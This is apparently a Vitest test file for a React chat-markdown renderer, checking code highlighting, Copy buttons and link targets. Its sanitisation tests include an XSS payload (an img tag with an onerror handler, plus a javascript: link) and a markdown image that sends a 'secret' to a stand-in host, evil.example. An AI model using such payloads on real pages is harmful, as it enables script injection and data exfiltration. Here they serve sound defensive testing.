import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";

import { ChatMarkdown } from "./markdown";

const render = (text: string) =>
  renderToStaticMarkup(<ChatMarkdown text={text} />);

describe("ChatMarkdown", () => {
  it("highlights fenced code and gives it a Copy button", () => {
    const markup = render("```ts\nconst answer = 42;\n```");

    expect(markup).toContain('class="hljs language-ts"');
    expect(markup).toContain('<span class="hljs-keyword">const</span>');
    expect(markup).toContain(">Copy</button>");
  });

  it("styles inline code as a chip, without a Copy button", () => {
    const markup = render("Run `pnpm check` first.");

    expect(markup).toContain('<code class="rounded bg-muted');
    expect(markup).not.toContain("Copy");
  });

  it("drops raw HTML and unsafe links", () => {
    const markup = render(
      '<img src=x onerror="alert(1)"> [click](javascript:alert(1))',
    );

    expect(markup).not.toContain("<img");
    expect(markup).not.toContain("onerror");
    expect(markup).not.toContain("javascript:");
  });

  it("drops images, so a reply can't load a URL by itself", () => {
    const markup = render("![x](https://evil.example/p?d=secret)");

    expect(markup).not.toContain("<img");
    expect(markup).not.toContain("evil.example");
  });

  it("opens links in a new tab", () => {
    expect(render("[docs](https://example.com)")).toContain(
      'target="_blank" rel="noopener noreferrer" href="https://example.com"',
    );
  });
});
